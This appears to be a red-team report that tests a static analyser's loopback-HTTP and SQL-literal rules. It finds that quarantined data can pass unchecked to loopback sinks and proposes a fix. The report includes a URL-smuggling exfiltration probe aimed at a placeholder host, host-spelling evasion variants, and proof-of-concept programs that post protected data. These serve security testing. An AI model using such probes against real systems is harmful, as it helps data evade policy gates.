# Red-team pass — №1140 (issue #2398, FOSVED-office-v2 #801): the census artifact lanes of the sink-clearance gate — the loopback bridge and the SQL template markers

- **Date:** 2026-12-23
- **Protocol:** №961 (the security-class requirement — an independent pass before the PR), §2–§3 of `docs/red-team-protocol.md`
- **Scope:** the two lanes the candidate branch `naryad-1140-census-loopback` (commit `8c0a5c71`) adds to the static sink-clearance gate — S1 the LOOPBACK BRIDGE (`src/semantic_census.rs::loopback_address_literal` / `loopback_bridge_site` / `fixed_clearance`, integrated at `src/semantic.rs:8047`, `:8132`, `:8224`; the runtime side `src/builtins/http.rs` — `builtin_http_post` `:1307`, `builtin_http_post_multipart` `:1922`, `builtin_http_post_stream_open` `:2822`, the SSRF guard `:865`), S2 the LITERAL TRUSTED POSITIONS (`literal_bottom_position` over `REQUEST_EGRESS_NAMES` + `builtins_classification::SQL_ARG_POSITIONS`), plus their interaction with the №950 interprocedural summary (`semantic.rs::compute_interproc_summary`, the probe re-entering `sink_clearance_violations`) and the №1032 policy matrix / №1059 `internal` / №1119 `sealed` / №335 quarantine rules at the loopback sites.
- **Method (honest):** SOURCE-LEVEL. This sandbox carries no Rust toolchain — no binary was built, no `mlog check` transcript exists. Every verdict below is pinned by reading the decision code of the candidate branch and stating the verdict the code MUST produce for the probe, citing file:line. This is the n1134 precedent adapted: **every verdict names what a test leg must assert**, and the executor lands those legs in the same PR (the existing pins live in `tests/naryad_1140_census_loopback.rs` and the unit legs in `src/semantic_census.rs`; the verdicts below do not assert anything a leg does not assert). All probe hosts are non-routable placeholders (RFC1918 / `.invalid`); probe programs are in `pocs/` as real mlog (dialect studied against `examples/` — `w1_consent_revoke.mlog`, `p_policy_matrix.mlog`, `metric_read.mlog`, `p30_db_params.mlog`).

## Verdict discipline (this pass's taxonomy)

- **BYPASS** — the promise TEXT is broken by behavior the decision code MUST produce (code path cited; full probe + reasoned observed behavior below). Permissive direction.
- **CAUGHT** — the gate refuses, as the promise requires (the fail-closed halves).
- **HOLDS** — holds by construction; a note records any precision inconsistency found on the way (over-refusal / inconsistency is not a bypass).
- **OVER-REFUSAL** — the decision code refuses a literal that the runtime parse proves truly loopback: promise 3's precision half («any literal that IS truly loopback should be accepted») is violated, in the SAFE direction — no leak opens. Not a bypass; recorded because the pass was ordered to test both directions of the lane's exactness.

## PROMISES.md (the claims attacked, verbatim)

1. The static sink-clearance gate (`mlog check`) refuses a private-labeled value (e.g. `env("KEY")`, or a literal carrying confidentiality markers per ADR-0161 §3 wording: «passport», «confidential», «secret» etc.) that egresses to a NETWORK sink (`http_post` / `http_post_multipart` / `http_post_stream_open` / `send_message` / query-request positions) with the PII_EGRESS_NETWORK / UNTRUSTED_EGRESS_NETWORK / SECRET_EGRESS_NETWORK classes.
2. A derived SQL string (concat/variable) at a SQL-carrier position refuses (SQL_DYNAMIC); a destructive SQL literal refuses (IRREVERSIBLE_NO_GRANT); the SQL template position treats ONLY a bare string literal as the trusted template.
3. NEW on this candidate branch: an http-family sink (`http_post` / `http_post_multipart` / `http_post_stream_open`) whose FIRST argument is a bare string literal pointing at the LOOPBACK host (`127.0.0.1`, `localhost`, `[::1]`) is classified IN-PROCESS — the network egress classes do not fire at that site. The lane must be EXACT: any string literal that is NOT truly a loopback destination must stay a network sink (fail closed). Any literal that IS truly loopback should be accepted (the promise is precision, not blanket weakening).
4. The user-declared policy matrix (`policy { sink S denies L; }`) still judges a loopback site; the reserved internal/sealed words and the quarantine rule are untouched.

## Probes

| # | Probe shape | Promise | The reasoned check verdict (source-level) | What a test leg must assert | Verdict |
|---|---|---|---|---|---|
| p01 | Userinfo trick — `http_post("http://localhost:4000@10.9.8.7:9999/exfil", "confidential passport 4321 654321", …)` (the payload literal carries the ADR-0161 §3 markers → private) | 3 fail-closed | `loopback_address_literal` rejects on `authority.contains('@')` (`semantic_census.rs:55-57`) → network sink → `clearance_failure` → `private-egress` (semantic.rs:8224→6839-6845) | `mlog check` refuses with the private-egress class at the site | **CAUGHT** |
| p02 | Lookalike hosts — `http://127.1:4000/call`, `http://127.0.0.2:4000/call` with a marker-labeled payload | 3 fail-closed | exact `LOOPBACK_HOSTS` compare never matches (`semantic_census.rs:74`) → both refuse | refuses both | **CAUGHT** (note: `127.1` IS runtime-loopback via the WHATWG IPv4 shorthand — the refusal is over-strict but safe; see p16) |
| p03 | Malformed authority — `http://[::1/x`, `http://127.0.0.1:port/x`, `http://127.0.0.1:/x` | 3 fail-closed | unclosed bracket (`split_once(']')` → None), non-digit port, empty port — all reject (`semantic_census.rs:58-72`) → refuse | refuses all three | **CAUGHT** (note: `:99999` is all-digits and lane-accepted while the runtime `Url::parse` fails on a >u16 port — the runtime errors loudly, no egress) |
| p04 | Scheme variance — `127.0.0.1:4000/call`, `//localhost:4000/call`, `ftp://127.0.0.1/x` | 3 fail-closed | only an `http://`/`https://` prefix enters the lane (`strip_prefix`, `semantic_census.rs:42-47`) → all refuse | refuses all three | **CAUGHT** |
| p05 | The sanctioned bridge — loopback literal address, payload = a «passport»-marker literal (direct site) AND the office shape: a `CallPython(src)` pattern body-posting loopback, called from another pattern with a marker-labeled payload | 3 precision | `loopback_bridge_site` true → `fixed_clearance` → None → both direct sites silent; the №950 probe of `CallPython` re-enters the same walk, records NO param_sinks fact for the loopback inner site, so the call site is clean | `mlog check` CLEAN (the №801 census 8→0 shape, both halves) | **HOLDS** |
| p06 | The bridge through an ADDRESS-PARAMETERIZED wrapper — `Post(url, body)` called with a loopback literal + a marker-labeled payload | 3 precision | the inner site's URL is an Ident → the №950 probe records `(http_post,0,"private-egress")` and `(http_post,1,"private-egress")` facts; the call-site re-decision (semantic.rs:7800, `sink_arg_label` + `clearance_failure`) has NO loopback lane → the payload refuses at the call site | refuses `Caller` with private-egress — while p05 (the same egress written directly) stays clean | **HOLDS** (precision inconsistency: the lane does not reach the wrapper shape — fail-closed direction) |
| p07 | THE quarantine bypass — `consent_revoke` cascade → `http_post("http://127.0.0.1:4000/notes", revoked, …)` | 4 (quarantine untouched) | **BYPASS** — full evidence below | refuses with the `poisoned` class at the http_post site (or the owner names a sanctioning boundary row — none exists) | **BYPASS** |
| p08 | The same bypass on the other family members — `http_post_multipart("http://127.0.0.1:4000/upload", {}, {note: revoked})`, `http_post_stream_open("http://127.0.0.1:4000/stream", revoked, {max_bytes: 10000, timeout_ms: 5000})` | 4 | **BYPASS** — same path, `LOOPBACK_BRIDGE_SINKS` covers all three names | refuses both sites with the `poisoned` class | **BYPASS** |
| p09 | Control — the same poisoned payload into non-loopback hosts (`http://10.9.8.7:4000/notes`, `http://internal-queue.invalid:4000/notes`) | 4 | `loopback_bridge` false → `clearance_failure` runs → `conf == Poisoned` → `Some("poisoned")` (semantic.rs:6806-6808) | refuses both with the `poisoned` class — proving the rule exists and p07/p08 are the lane's omission | **CAUGHT** |
| p10 | `policy { sink http_post denies pii; }` + a `String<public, pii>` entity into a loopback http_post | 4 (matrix judges) | `user_msg` is computed before the fixed branch (semantic.rs:8209-8212) and reported in the else-if chain a loopback site falls into (semantic.rs:8287-8297) → `[CLEARANCE] pii -> http_post` | refuses with the user-clearance class naming pii | **CAUGHT** |
| p11 | The reserved `internal` word (№1059 `metric_get`) riding a derived string into a loopback http_post, no release row | 4 (reserved words) | `internal_blocked` (semantic.rs:8213-8214, 8267-8286) fires after the skipped fixed clearance | refuses with the user-clearance class naming `internal` | **CAUGHT** |
| p12 | The №1140 InitDB shape — `db_execute("CREATE TABLE IF NOT EXISTS secrets_store (key TEXT, secret_ref TEXT)")` (bare literal, marker words) | 2 | `literal_bottom_position("db_execute", 0, lit)` → `sql_arg_position == Some(0)` ∧ StringLit → `Label::bottom()` (semantic_census.rs:95-99) → silent | `mlog check` CLEAN | **HOLDS** |
| p13 | Derived SQL — `db_execute("CREATE TABLE " + t + " (key TEXT)")` and a concat of two literals | 2 | `check_sql_dynamic` (audit.rs:894) over `SQL_ARG_POSITIONS`: a BinaryOp/Ident never carries the literal type (sql_label demotion) → SQL_DYNAMIC Error; enforced on the compile path (`enforce_compile_gates`, lib.rs:613) | SQL_DYNAMIC Error at both sites | **CAUGHT** |
| p14 | Destructive literal — `db_execute("DROP TABLE secrets_store")`, `db_execute("DELETE FROM secrets_store")` | 2 | the CONTENT gate runs BEFORE the label calc (semantic.rs:8064-8082, `DESTRUCTIVE_SQL_VOCAB`) — unaffected by №1140 → `irreversible-content` | refuses both | **CAUGHT** |
| p15 | SSOT coverage — marker DDL literal at `pg_exec` (position 0), `query_row` (a Source, outside the sink walk), a params LIST at `db_execute` position 1 | 2 | every `SQL_ARG_POSITIONS` entry rides the same `literal_bottom_position`; a list arg is not a StringLit (and `expr_label` of a list joins item bottoms — the marker rule has never looked inside lists) → clean | `mlog check` CLEAN | **HOLDS** (note: `db_execute_with_grant` position 1 not exercised — needs a grant handle; boundary below) |
| p16 | The over-refusal family — trailing dot `127.0.0.1.`, integer host `2130706433`, full-form IPv6 `[0:0:0:0:0:0:0:1]`, single-slash `http:/127.0.0.1:4000/x`, tab-stripped `http://127.0.0.1<TAB>:4000/x` — each with a marker-labeled payload | 3 precision | the lane refuses every shape (the host string is not EXACTLY in `LOOPBACK_HOSTS`), while the runtime parse (`reqwest::Url` = WHATWG) resolves each to a loopback host — the same parse `builtin_http_post`/`check_url_ssrf` apply (http.rs:872, :1343, :1377) | each refuses → SAFE direction; precision parity would require the lane to accept them | **OVER-REFUSAL** (promise-3 precision regression, no leak) |

## Full evidence for the BYPASS

### p07 — the quarantine rule does not judge a loopback site (promise 4 broken)

**Probe source** (`pocs/p07_poisoned_loopback_bypass.mlog`, verbatim):

```
pattern RevokeBridge(tick: String) -> String {
  let granted = consent_grant("patient-record-42", "gdpr", "patient-1")
  let revoked = consent_revoke(granted, "gdpr")
  let _ = http_post("http://127.0.0.1:4000/notes", revoked, "application/json")
  return quarantine_write(revoked, "gdpr revoked by patient")
}

flow Main { input: String = "x" -> RevokeBridge -> output }
```

**Reasoned observed behavior** — the verdict the decision code MUST produce:

1. `consent_revoke` seeds the ABSORBING quarantine label: `label_source` returns `Some(Label { conf: Poisoned, integrity: Untrusted, … })` for `consent_revoke` (semantic.rs:1945-1953, «poison is ABSORBING … ADR-0154 §2.1»). The let-binding seeds `env["revoked"] = Poisoned`; the `quarantine_write` return site stays the legal egress.
2. The sink walk computes the loopback verdict ONCE per site: `let loopback_bridge = census::loopback_bridge_site("http_post", args)` (semantic.rs:8047) — arg 0 is the bare literal `"http://127.0.0.1:4000/notes"` → `loopback_address_literal` parses the authority `127.0.0.1:4000` (no `@`, digit port, host in `LOOPBACK_HOSTS`) → **true**.
3. For arg 1 (`revoked`), `census::site_arg_label` (semantic.rs:8132) → not a request-kind name, not a SQL position → `sink_arg_label` → `expr_label(Ident)` → **Poisoned**.
4. `census::fixed_clearance("http_post", &label, loopback_bridge)` (semantic.rs:8224; semantic_census.rs:120-129) returns **None** because `loopback_bridge` is true — `clearance_failure` NEVER RUNS, and it is exactly `clearance_failure` that carries the quarantine refusal: `if label.conf == Conf::Poisoned { return Some("poisoned") }` (semantic.rs:6806-6808, «Quarantine clears nothing, anywhere (ADR-0154 §2.1)»).
5. The chain that follows the skipped fixed gate judges only the USER axis — `sealed_blocked` (semantic.rs:8246), `internal_blocked` (semantic.rs:8267), `user_msg` (semantic.rs:8287). `Poisoned` is a CONF-axis fact; with no policy rows declared, every branch is empty. **No SinkViolation is produced. The program passes `mlog check`.**
6. No other static lane refuses: audit.rs `QUARANTINE_EGRESS` fires only at `quarantine_write`/`consent_ledger_export` call sites (audit.rs:6643-6648 — the LEGAL egress event); the audit taint lanes (SECRET_LEAK, CANARY_LEAK) key on env()/canary sources, not on the consent cascade.
7. No runtime backstop: the №952 runtime value-label line seeds return labels from `runtime_labels.rs::source_return_label`, which has NO `consent_revoke` arm (falls to `_ => Label::bottom()`) — the runtime label of `revoked` is bottom, so `runtime_sink_check` (vm.rs:1523) is silent too. In the sanctioned №801 posture (`METALOGOS_HTTP_ALLOW_PRIVATE=1`, the in-process bridge), the quarantined value is POSTED to the loopback channel with both gates quiet. (Without the env opt-out the RUNTIME SSRF guard would refuse the loopback connection itself — an environmental network refusal, not the quarantine verdict the promise promises.)
8. Pre-№1140 (the parent commit `8ddbee83`) the same program REFUSED: the integration point was `if let Some(reason) = clearance_failure(name, &label)` (see the candidate commit's own diff of semantic.rs:8221) → `Some("poisoned")`.

**Why this breaks the promise text:** promise 4 says «the reserved internal/sealed words and the quarantine rule are untouched» — and the branch's own doc comment (`semantic_census.rs:117-119`) claims «the user matrix, the reserved words and **the quarantine rule** still judge at the site». The code contradicts both: the quarantine refusal lives INSIDE `clearance_failure`, and `fixed_clearance` short-circuits that whole function. The sealed/internal words and the №1032 matrix are re-implemented OUTSIDE the skipped function (they still judge — p10/p11 prove it); the quarantine rule is NOT re-implemented anywhere outside it. The fix is mechanical — `fixed_clearance` must still yield `Some("poisoned")` when `label.conf == Conf::Poisoned` before honoring the loopback bridge — and the test leg for it is the p07 probe (RED on the candidate, GREEN after the fix).

### p08 — the same hole across the whole http family

**Probe source** (`pocs/p08_poisoned_family_multipart_stream.mlog`, verbatim):

```
pattern RevokeFamily(tick: String) -> String {
  let granted = consent_grant("patient-record-42", "gdpr", "patient-1")
  let revoked = consent_revoke(granted, "gdpr")
  let _ = http_post_multipart("http://127.0.0.1:4000/upload", {}, {note: revoked})
  let _ = http_post_stream_open("http://127.0.0.1:4000/stream", revoked, {max_bytes: 10000, timeout_ms: 5000})
  return quarantine_write(revoked, "gdpr revoked by patient")
}

flow Main { input: String = "x" -> RevokeFamily -> output }
```

**Reasoned observed behavior:** identical path — `LOOPBACK_BRIDGE_SINKS = &["http_post", "http_post_multipart", "http_post_stream_open"]` (semantic_census.rs:28-29), both names are Role::Sink (builtins_classification.rs:236 for `http_post_stream_open`), both addresses are loopback literals → `fixed_clearance` → None at BOTH sites → the poisoned refusal never fires; runtime labels bottom (no `consent_revoke` arm in `source_return_label`). The same one-line fix in `fixed_clearance` closes both probes — they are one hole, probed at all three family members.

## Tally

- **BYPASS: 1 hole / 2 probes** — p07, p08 (the quarantine/poisoned refusal is skipped wholesale at loopback http sites; promise 4's «the quarantine rule [is] untouched» is broken by the code path `semantic.rs:8224 → semantic_census.rs:120-129` bypassing `semantic.rs:6806-6808`).
- **CAUGHT: 9** — p01, p02, p03, p04, p09, p10, p11, p13, p14 — every fail-closed shape the pass attacked held: the userinfo trick, the lookalike hosts, the malformed authorities, the scheme variance, the real-host poisoned control, the №1032 matrix and the reserved `internal` word on the loopback lane, SQL_DYNAMIC and IRREVERSIBLE_NO_GRANT.
- **HOLDS: 4** — p05 (the sanctioned bridge, clean as promised), p06 (the wrapper shape — precision inconsistency, fail-closed direction), p12, p15 (the SQL trusted-template rule; the SSOT coverage holds).
- **OVER-REFUSAL: 4 shapes / 1 probe** — p16 (plus the p02 `127.1` note and the p03 `:99999` note): truly-loopback literals the lane refuses; the fail-closed half is intact, the precision half («any literal that IS truly loopback should be accepted») is not met for these spellings.
- **0 URL-shape bypass found.** The exhaustive static-vs-WHATWG divergence analysis found NO string the lane accepts as loopback while the runtime connects elsewhere: every parser divergence (backslash-as-slash, tab/LF/CR stripping, percent-decoding, IDNA mapping, IPv4 shorthand, trailing dot, slash runs after the scheme, `@` placement, zone ids) makes the runtime's authority a SHORTER-or-equal string than the lane's — and the lane accepts only exact `127.0.0.1` / `localhost` / `::1` (+ digit port), so every divergence lands on the lane REFUSING, never over-accepting. The lane's fail-closed half is exact.

## Boundaries (honest scope)

- **Source-level, no binary.** No `mlog check` transcript exists in this pass; the sandbox carries no Rust toolchain. Every verdict is the code's must-produce behavior with the path cited, pinned by test legs the executor lands in the same PR (per the coordinator's method contract). The two BYPASS legs are RED-as-written against the candidate — they must FAIL (asserting the poisoned refusal) until `fixed_clearance` is fixed.
- The interprocedural surface was probed at two shapes (the sanctioned inner-literal bridge p05; the address-parameterized wrapper p06). The tool-method summary shape (`T.send(...)`) rides the same machinery (semantic.rs:3288-3333) and was not separately probed.
- `db_execute_with_grant` / `pg_exec_with_grant` (SQL at position 1) were not exercised — constructing a grant-handle value was out of reach of the dialect study; the SSOT entry is read by the same `literal_bottom_position` code, so p15's coverage claim for that row is by-construction, not by-probe.
- The reserved `sealed` word was not probed (constructing a seal-set needs gate declarations); the code path (`sealed_blocked` at semantic.rs:8246) is OUTSIDE the skipped `clearance_failure` and reads as intact — asserted by construction only.
- The runtime connection target was reasoned from the WHATWG parse semantics that `reqwest::Url` (the `url` crate) implements — the exact parse the runtime builtins apply (`check_url_ssrf` http.rs:872, `check_url_host_allowed` http.rs:1002, the request build http.rs:1377). No live socket was opened (no network access by contract).
- The runtime SSRF guard (loopback blocked by default, `is_blocked_address` http.rs:770) means the p07/p08 egress only EXECUTES in the sanctioned №801 posture (`METALOGOS_HTTP_ALLOW_PRIVATE=1`); the bypass reported is a STATIC-gate break (the promise's own words) plus the static/runtime divergence the branch's honest-scope note did not list for the poisoned axis.
- The №951 request-position literal rule (the «request» kind — `http_get`/`web_search`/… — where ANY bare literal at ANY position is bottom) is PRE-EXISTING behavior, not moved by №1140 (`git show 8c0a5c71` confirms the old inline rule had the same all-positions scope); the promise-1 wording-marker claim was probed only where №1140 could have moved it (network-kind http sinks, SQL carriers).

## Conclusion

16 probes: **1 BYPASS hole (2 probes), 9 CAUGHT, 4 HOLDS, 4 over-refusal shapes (1 probe)**, 0 URL-shape bypass. The headline: **the loopback lane skips the quarantine rule** — `fixed_clearance` short-circuits the whole `clearance_failure`, so a `consent_revoke`-poisoned value posts to `http://127.0.0.1/…` (and to the multipart/stream_open siblings) with the static gate silent, no runtime backstop (the runtime never seeds Poisoned), and the branch's own doc comment and promise text claiming the quarantine rule still judges. The fix is one branch in `fixed_clearance` (`poisoned` still refuses before the bridge lift); the p07/p08 legs pin it. Everything else the promise sheet claims held: the URL lane fails closed on every smuggling shape probed (the divergence analysis found no over-accepting string), the №1032 matrix and the reserved words still judge loopback sites, and the SQL trusted-template rule is exact in the direction promised — with a residual over-refusal family (p16) the owner may adopt as precision follow-up.
